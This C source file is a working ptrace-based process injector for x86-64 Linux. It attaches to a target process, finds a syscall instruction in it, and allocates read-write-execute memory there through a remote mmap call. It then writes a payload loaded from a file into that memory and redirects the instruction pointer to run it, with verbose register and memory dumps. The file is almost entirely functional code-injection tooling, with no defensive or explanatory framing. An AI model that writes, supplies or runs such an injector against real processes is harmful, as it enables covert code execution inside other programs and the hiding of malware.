#define _GNU_SOURCE
#include <errno.h>
#include <limits.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ptrace.h>
#include <sys/wait.h>
#include <sys/user.h>
#include <sys/syscall.h>
#include <sys/mman.h>
#include <unistd.h>

#include "injector.h"

int findSyscallInstruction(pid_t pid, unsigned long *syscall_addr)
{
  char maps_path[256];
  FILE *maps_file;
  char line[512];
  unsigned long start, end;
  char perms[5];

  snprintf(maps_path, sizeof(maps_path), "/proc/%d/maps", pid);
  maps_file = fopen(maps_path, "r");

  if (maps_file == NULL) {
    perror("Failed to open maps");
    return 1;
  }

  while (fgets(line, sizeof(line), maps_file)) {
    if (sscanf(line, "%lx-%lx %s", &start, &end, perms) != 3)
      continue;

    if (perms[2] != 'x')
      continue;

    for (unsigned long addr = start; addr < end - 1; addr++) {
      unsigned char buf[2];
      errno = 0;

      long val = ptrace(PTRACE_PEEKTEXT, pid, addr, NULL);
      if (errno != 0)
        break;

      buf[0] = val & 0xFF;
      buf[1] = (val >> 8) & 0xFF;

      if (buf[0] == 0x0f && buf[1] == 0x05) {
        *syscall_addr = addr;
        fclose(maps_file);
        printf("Found syscall instruction at 0x%lx\n", addr);
        return 0;
      }
    }
  }

  fclose(maps_file);
  fprintf(stderr, "Error: No syscall instruction found\n");
  return 1;
}

int executeSyscall(pid_t pid, unsigned long syscall_addr)
{
  struct user_regs_struct regs;

  if (getRegisters(pid, &regs) != 0)
    return 1;

  unsigned long saved_rip = regs.rip;
  regs.rip = syscall_addr;

  if (setRegs(pid, &regs) != 0)
    return 1;

  if (ptrace(PTRACE_SINGLESTEP, pid, NULL, NULL) == -1) {
    perror("ptrace SINGLESTEP failed");
    return 1;
  }

  int status;
  if (waitpid(pid, &status, 0) == -1) {
    perror("waitpid");
    return 1;
  }

  return 0;
}

int loadPayloadFile(const char *path, unsigned char **payload,
                    size_t *payload_size)
{
  FILE *file = fopen(path, "rb");
  long file_size;

  if (file == NULL)
  {
    perror("Failed to open payload file");
    return 1;
  }

  if (fseek(file, 0, SEEK_END) != 0 ||
      (file_size = ftell(file)) <= 0 ||
      fseek(file, 0, SEEK_SET) != 0)
  {
    fprintf(stderr, "Error: Failed to determine payload size\n");
    fclose(file);
    return 1;
  }

  *payload_size = (size_t)file_size;
  *payload = malloc(*payload_size);
  if (*payload == NULL)
  {
    fprintf(stderr, "Error: Memory allocation failed\n");
    fclose(file);
    return 1;
  }

  if (fread(*payload, 1, *payload_size, file) != *payload_size)
  {
    fprintf(stderr, "Error: Failed to read complete payload file\n");
    free(*payload);
    *payload = NULL;
    fclose(file);
    return 1;
  }

  fclose(file);
  return 0;
}

int add2NopTOPayload(unsigned char **payload, size_t *payload_size)
{
  unsigned char *expanded;

  if (payload == NULL || *payload == NULL || payload_size == NULL ||
      *payload_size > (size_t)-1 - 2)
  {
    fprintf(stderr, "Error: Invalid payload or payload size\n");
    return 1;
  }

  expanded = realloc(*payload, *payload_size + 2);
  if (expanded == NULL)
  {
    fprintf(stderr, "Error: Failed to expand payload for NOP prefix\n");
    return 1;
  }

  memmove(expanded + 2, expanded, *payload_size);
  expanded[0] = 0x90;
  expanded[1] = 0x90;

  *payload = expanded;
  *payload_size += 2;
  return 0;
}

int remoteMmap(pid_t pid, size_t size, unsigned long *address)
{
  struct user_regs_struct regs, original_regs;
  unsigned long syscall_addr;

  // Save original registers
  if (getRegisters(pid, &original_regs) != 0)
    return 1;

  // Find a syscall instruction to use
  if (findSyscallInstruction(pid, &syscall_addr) != 0)
    return 1;

  // Prepare registers for mmap syscall
  regs = original_regs;
  regs.rax = SYS_mmap;
  regs.rdi = 0;
  regs.rsi = size;
  regs.rdx = PROT_READ | PROT_WRITE | PROT_EXEC;
  regs.r10 = MAP_PRIVATE | MAP_ANONYMOUS;
  regs.r8 = -1;
  regs.r9 = 0;
  regs.rip = syscall_addr;

  if (setRegs(pid, &regs) != 0)
    return 1;

  // Execute the syscall instruction
  if (ptrace(PTRACE_SINGLESTEP, pid, NULL, NULL) == -1) {
    perror("ptrace SINGLESTEP failed");
    return 1;
  }

  int status;
  if (waitpid(pid, &status, 0) == -1) {
    perror("waitpid");
    return 1;
  }

  // Get the return value from rax (the address returned by mmap)
  if (getRegisters(pid, &regs) != 0)
    return 1;
  *address = regs.rax;

  printf("DEBUG: mmap returned 0x%lx\n", *address);

  // Restore original registers
  if (setRegs(pid, &original_regs) != 0)
    return 1;

  return 0;
}

int remoteMprotect(pid_t pid, unsigned long address, size_t size, int protection)
{
  struct user_regs_struct regs, original_regs;
  unsigned long syscall_addr;

  // Save original registers
  if (getRegisters(pid, &original_regs) != 0)
    return 1;

  // Find a syscall instruction to use
  if (findSyscallInstruction(pid, &syscall_addr) != 0)
    return 1;

  // Prepare registers for mprotect syscall
  regs = original_regs;
  regs.rax = SYS_mprotect;
  regs.rdi = address;
  regs.rsi = size;
  regs.rdx = protection;
  regs.rip = syscall_addr;

  if (setRegs(pid, &regs) != 0)
    return 1;

  // Execute the syscall instruction
  if (ptrace(PTRACE_SINGLESTEP, pid, NULL, NULL) == -1) {
    perror("ptrace SINGLESTEP failed");
    return 1;
  }

  int status;
  if (waitpid(pid, &status, 0) == -1) {
    perror("waitpid");
    return 1;
  }

  // Restore original registers
  if (setRegs(pid, &original_regs) != 0)
    return 1;

  return 0;
}
int validateMemoryPermissions(pid_t pid, unsigned long address, size_t size)
{
  char maps_path[256];
  FILE *maps_file;
  char line[512];
  unsigned long start, end;
  char perms[5];
  int has_read = 0, has_write = 0, has_exec = 0;

  snprintf(maps_path, sizeof(maps_path), "/proc/%d/maps", pid);
  maps_file = fopen(maps_path, "r");
  if (!maps_file) {
    perror("Failed to open /proc/pid/maps");
    return 1;
  }

  printf("\n📋 VALIDATING MEMORY PERMISSIONS:\n");
  printf("   Target address: 0x%016lx\n", address);
  printf("   Size: %zu bytes\n", size);
  printf("   Expected: r-xp (READ | EXEC)\n\n");

  while (fgets(line, sizeof(line), maps_file)) {
    if (sscanf(line, "%lx-%lx %s", &start, &end, perms) == 3) {
      if (address >= start && address < end) {
        printf("   ✓ Found in maps:\n");
        printf("     Address range: 0x%lx - 0x%lx\n", start, end);
        printf("     Permissions: %s\n", perms);

        has_read = (perms[0] == 'r');
        has_write = (perms[1] == 'w');
        has_exec = (perms[2] == 'x');

        printf("     Read:  %s ✓\n", has_read ? "YES" : "NO ❌");
        printf("     Write: %s ✓\n", has_write ? "YES" : "NO ❌");
        printf("     Exec:  %s %s\n", has_exec ? "YES" : "NO", has_exec ? "✓" : "❌");

        fclose(maps_file);

        if (!has_exec) {
          printf("\n   ❌ CRITICAL: Memory is NOT executable!\n");
          printf("   This is why the payload is crashing!\n\n");
          return 1;
        }

        if (!has_read || !has_write) {
          printf("\n   ⚠️  WARNING: Missing read or write permissions!\n\n");
        }

        printf("   ✓ All required permissions are set!\n\n");
        return 0;
      }
    }
  }

  fclose(maps_file);
  printf("   ❌ Address 0x%lx not found in /proc/%d/maps!\n", address, pid);
  return 1;
}

int processContinue(pid_t pid)
{
  if (ptrace(PTRACE_CONT, pid, NULL, NULL) == -1)
  {
    perror("ptrace CONT failed");
    return 1;
  }
  return 0;
}

int singleStepPayload(pid_t pid, int max_steps)
{
  int status;
  struct user_regs_struct regs;

  printf("\n🔍 SINGLE-STEPPING THROUGH PAYLOAD (%d instructions max):\n", max_steps);
  printf("╔════════════════════════════════════════════════════════════════╗\n");

  for (int step = 0; step < max_steps; step++) {
    if (ptrace(PTRACE_SINGLESTEP, pid, NULL, NULL) == -1) {
      perror("ptrace SINGLESTEP failed");
      return 1;
    }

    if (waitpid(pid, &status, 0) == -1) {
      perror("waitpid failed");
      return 1;
    }

    if (getRegisters(pid, &regs) != 0) {
      printf("Failed to get registers\n");
      return 1;
    }

    printf("║ Step %3d │ RIP: 0x%016lx │ RAX: 0x%016lx │ RSP: 0x%016lx ║\n",
           step, regs.rip, regs.rax, regs.rsp);

    if (WIFEXITED(status)) {
      printf("║ ✓ Process exited with code: %d\n", WEXITSTATUS(status));
      printf("╚════════════════════════════════════════════════════════════════╝\n");
      return 0;
    }

    if (WIFSIGNALED(status)) {
      int sig = WTERMSIG(status);
      printf("║ ❌ Process terminated by signal: %d at step %d\n", sig, step);
      printf("╚════════════════════════════════════════════════════════════════╝\n");
      return 1;
    }

    if (WIFSTOPPED(status)) {
      int sig = WSTOPSIG(status);
      if (sig != SIGTRAP) {
        printf("║ ❌ Process stopped by signal: %d at step %d\n", sig, step);
        printf("╚════════════════════════════════════════════════════════════════╝\n");
        return 1;
      }
    }
  }

  printf("║ ... (max steps reached)\n");
  printf("╚════════════════════════════════════════════════════════════════╝\n");
  return 0;
}

int waitForProcessStop(pid_t pid)
{
  int status;
  pid_t result = waitpid(pid, &status, 0);

  if (result == -1) {
    perror("waitpid failed");
    return 1;
  }

  if (WIFEXITED(status)) {
    printf("Process %d exited with code: %d\n", pid, WEXITSTATUS(status));
  } else if (WIFSIGNALED(status)) {
    printf("Process %d terminated by signal: %d\n", pid, WTERMSIG(status));
  } else if (WIFSTOPPED(status)) {
    printf("Process %d stopped by signal: %d\n", pid, WSTOPSIG(status));
  }

  return 0;
}

int attachToProcess(pid_t pid)
{
  if (ptrace(PTRACE_ATTACH, pid, NULL, NULL) == -1)
  {
    perror("ptrace ATTACH failed");
    return 1;
  }

  int status;
  if (waitpid(pid, &status, 0) == -1) {
    perror("waitpid");
    return 1;
  }
  return 0;
}

int writePayloadToProcess(pid_t pid, const unsigned char *payload,
                          size_t payload_size, unsigned long address)
{
  for (size_t i = 0; i < payload_size; i += sizeof(long))
  {
    long word = 0;
    size_t remaining = payload_size - i;
    size_t count = remaining < sizeof(word) ? remaining : sizeof(word);

    memcpy(&word, payload + i, count);
    if (ptrace(PTRACE_POKETEXT, pid, address + i, word) == -1)
    {
      perror("ptrace POKETEXT failed");
      return 1;
    }
  }
  return 0;
}

int readRemoteMemory(pid_t pid, unsigned long addr, unsigned char *buffer, size_t size)
{
  size_t bytes_read = 0;
  while (bytes_read < size) {
    long word = ptrace(PTRACE_PEEKTEXT, pid, addr + bytes_read, NULL);
    if (word == -1 && errno != 0) {
      perror("ptrace PEEKTEXT failed");
      return 1;
    }

    size_t remaining = size - bytes_read;
    size_t to_copy = remaining < sizeof(word) ? remaining : sizeof(word);
    memcpy(buffer + bytes_read, &word, to_copy);
    bytes_read += to_copy;
  }
  return 0;
}

void logProcessInfo(pid_t pid, unsigned long address, size_t payload_size)
{
  unsigned char *remote_buffer = malloc(payload_size);
  if (!remote_buffer) {
    fprintf(stderr, "Failed to allocate buffer for remote memory\n");
    return;
  }

  if (readRemoteMemory(pid, address, remote_buffer, payload_size) != 0) {
    fprintf(stderr, "Failed to read remote memory\n");
    free(remote_buffer);
    return;
  }

  printf("\n╔════════════════════════════════════════════════════════════════╗\n");
  printf("║                      PROCESS INJECTION INFO                    ║\n");
  printf("╠════════════════════════════════════════════════════════════════╣\n");
  printf("║ Target PID:        %-45d ║\n", pid);
  printf("║ Payload Address:   0x%-44lx ║\n", address);
  printf("║ Payload Size:      %-45zu bytes ║\n", payload_size);
  printf("╠════════════════════════════════════════════════════════════════╣\n");
  printf("║                         MEMORY DUMP                            ║\n");
  printf("╠════════════════════════════════════════════════════════════════╣\n");

  const size_t BYTES_PER_ROW = 16;

  for (size_t i = 0; i < payload_size; i += BYTES_PER_ROW) {
    printf("║ 0x%016lx │ ", address + i);

    for (size_t j = 0; j < BYTES_PER_ROW; j++) {
      if (i + j < payload_size) {
        printf("%02x ", remote_buffer[i + j]);
      } else {
        printf("   ");
      }
      if (j == 7) printf("  ");
    }

    printf("│ ");

    for (size_t j = 0; j < BYTES_PER_ROW; j++) {
      if (i + j < payload_size) {
        unsigned char c = remote_buffer[i + j];
        if (c >= 32 && c < 127) {
          printf("%c", c);
        } else {
          printf(".");
        }
      }
    }
    printf(" ║\n");
  }

  printf("╚════════════════════════════════════════════════════════════════╝\n\n");
  free(remote_buffer);
}

void printAllRegisters(struct user_regs_struct *regs)
{
  printf("\n╔════════════════════════════════════════════════════════════════╗\n");
  printf("║                      PROCESS REGISTERS                         ║\n");
  printf("╠════════════════════════════════════════════════════════════════╣\n");
  printf("║ RAX: 0x%016lx  │  RBX: 0x%016lx ║\n", regs->rax, regs->rbx);
  printf("║ RCX: 0x%016lx  │  RDX: 0x%016lx ║\n", regs->rcx, regs->rdx);
  printf("║ RSI: 0x%016lx  │  RDI: 0x%016lx ║\n", regs->rsi, regs->rdi);
  printf("║ RBP: 0x%016lx  │  RSP: 0x%016lx ║\n", regs->rbp, regs->rsp);
  printf("║ R8:  0x%016lx  │  R9:  0x%016lx ║\n", regs->r8, regs->r9);
  printf("║ R10: 0x%016lx  │  R11: 0x%016lx ║\n", regs->r10, regs->r11);
  printf("║ R12: 0x%016lx  │  R13: 0x%016lx ║\n", regs->r12, regs->r13);
  printf("║ R14: 0x%016lx  │  R15: 0x%016lx ║\n", regs->r14, regs->r15);
  printf("║ RIP: 0x%016lx  │ RFLAGS: 0x%016lx ║\n", regs->rip, regs->eflags);
  printf("║ CS:  0x%04llx              │  SS:  0x%04llx             ║\n", regs->cs, regs->ss);
  printf("╚════════════════════════════════════════════════════════════════╝\n\n");
}

void printRemoteStack(pid_t pid, unsigned long rsp, size_t num_bytes)
{
  unsigned char *stack_data = malloc(num_bytes);
  if (!stack_data) {
    fprintf(stderr, "Failed to allocate buffer for stack\n");
    return;
  }

  if (readRemoteMemory(pid, rsp, stack_data, num_bytes) != 0) {
    fprintf(stderr, "Failed to read remote stack\n");
    free(stack_data);
    return;
  }

  printf("\n╔════════════════════════════════════════════════════════════════╗\n");
  printf("║                    PROCESS STACK (RSP AREA)                    ║\n");
  printf("╠════════════════════════════════════════════════════════════════╣\n");

  const size_t BYTES_PER_ROW = 16;
  for (size_t i = 0; i < num_bytes; i += BYTES_PER_ROW) {
    printf("║ 0x%016lx │ ", rsp + i);

    for (size_t j = 0; j < BYTES_PER_ROW; j++) {
      if (i + j < num_bytes) {
        printf("%02x ", stack_data[i + j]);
      } else {
        printf("   ");
      }
      if (j == 7) printf("  ");
    }

    printf("│ ");

    for (size_t j = 0; j < BYTES_PER_ROW; j++) {
      if (i + j < num_bytes) {
        unsigned char c = stack_data[i + j];
        if (c >= 32 && c < 127) {
          printf("%c", c);
        } else {
          printf(".");
        }
      }
    }
    printf(" ║\n");
  }

  printf("╚════════════════════════════════════════════════════════════════╝\n\n");
  free(stack_data);
}

int detachFromProcess(pid_t pid)
{
  if (ptrace(PTRACE_DETACH, pid, NULL, NULL) == -1)
  {
    perror("ptrace DETACH failed");
    return 1;
  }
  return 0;
}

int getRegisters(pid_t pid, struct user_regs_struct *regs)
{
  if (ptrace(PTRACE_GETREGS, pid, NULL, regs) == -1)
  {
    perror("ptrace GETREGS failed");
    return 1;
  }
  return 0;
}

int setRegs(pid_t pid, struct user_regs_struct *regs)
{
  if (ptrace(PTRACE_SETREGS, pid, NULL, regs) == -1)
  {
    perror("ptrace SETREGS failed");
    return 1;
  }
  return 0;
}

int parsePid(pid_t *pid, char **argv)
{
  errno = 0;
  char *pid_end;
  long parsed_pid;

  parsed_pid = strtol(argv[2], &pid_end, 10);
  if (errno != 0 || *argv[2] == '\0' || *pid_end != '\0' ||
      parsed_pid <= 0 || parsed_pid > INT_MAX)
  {
    fprintf(stderr, "Error: Invalid PID: %s\n", argv[2]);
    return 1;
  }
  *pid = (pid_t)parsed_pid;
  return 0;
}

int main(int argc, char **argv)
{
  pid_t pid;
  unsigned long address = 0;
  unsigned char *payload = NULL;
  size_t payload_size;
  struct user_regs_struct regs;
  long rip_offset = 2;

  if (argc < 3 || argc > 4)
  {
    fprintf(stderr, "Usage: %s <payload.bin> <pid> [rip_offset]\n", argv[0]);
    fprintf(stderr, "  rip_offset: Instruction pointer offset (default: 2, skip 2 NOPs)\n");
    return 1;
  }

  if (argc == 4)
  {
    rip_offset = strtol(argv[3], NULL, 0);
    printf("Using custom RIP offset: %ld (0x%lx)\n", rip_offset, rip_offset);
  } else {
    printf("Using default RIP offset: %ld (0x%lx)\n", rip_offset, rip_offset);
  }

  if (loadPayloadFile(argv[1], &payload, &payload_size) != 0)
    return 1;

    printf("payload loaded from %s, size: %zu bytes\n", argv[1], payload_size);
    
  if (add2NopTOPayload(&payload, &payload_size) != 0)
  {
    free(payload);
    return 1;
  }

  if (parsePid(&pid, argv) != 0)
  {
    free(payload);
    return 1;
  }
  

  if (attachToProcess(pid) != 0) {
    fprintf(stderr, "Failed to attach to process\n");
    return 1;
  }
  printf("Attached to process %d\n", pid);

  if (remoteMmap(pid, payload_size, &address) != 0) {
    fprintf(stderr, "Failed to allocate memory in remote process\n");
    return 1;
  }
  printf("Allocated memory at address 0x%lx\n", address);

  if (remoteMprotect(pid, address, payload_size, PROT_READ | PROT_WRITE | PROT_EXEC) != 0) {
    fprintf(stderr, "Failed to set memory protection\n");
    return 1;
  }
  printf("Set memory protection to PROT_READ | PROT_WRITE | PROT_EXEC\n");

  if (validateMemoryPermissions(pid, address, payload_size) != 0) {
    fprintf(stderr, "Memory permissions validation FAILED!\n");
    detachFromProcess(pid);
    free(payload);
    return 1;
  }

  logProcessInfo(pid, address, payload_size);

  if (writePayloadToProcess(pid, payload, payload_size, address) != 0) {
    fprintf(stderr, "Failed to write payload\n");
    return 1;
  }
  printf("Payload written to process memory\n");

  logProcessInfo(pid, address, payload_size);

  if (getRegisters(pid, &regs) != 0) {
    fprintf(stderr, "Failed to get registers\n");
    return 1;
  }
  printf("Retrieved registers\n");
  regs.rip = address + rip_offset;

  if (setRegs(pid, &regs) != 0) {
    fprintf(stderr, "Failed to set registers\n");
    return 1;
  }
  printf("Set instruction pointer to payload address + 0x%lx\n", rip_offset);

  struct user_regs_struct verify_regs;
  if (getRegisters(pid, &verify_regs) != 0) {
    fprintf(stderr, "Failed to verify registers\n");
    return 1;
  }

  printf("\n⚠️  VERIFYING REGISTERS IN REMOTE PROCESS:\n");
  printf("   Expected RIP: 0x%016lx (address + 0x%lx)\n", address + rip_offset, rip_offset);
  printf("   Actual RIP:   0x%016lx\n", verify_regs.rip);
  if (verify_regs.rip != address + rip_offset) {
    printf("   ⚠️  RIP offset mismatch (kernel may adjust on single-step)\n\n");
  } else {
    printf("   ✓ RIP correctly set\n\n");
  }

  printAllRegisters(&verify_regs);
  printRemoteStack(pid, verify_regs.rsp, 256);

  if (singleStepPayload(pid, payload_size) != 0) {
    fprintf(stderr, "Payload execution failed or completed\n");
  }

  if (detachFromProcess(pid) != 0) {
    fprintf(stderr, "Failed to detach from process\n");
    return 1;
  }
  printf("\nDetached from process %d\n", pid);

  printf("Injection complete for PID %d\n", pid);
  free(payload);

  return 0;
}
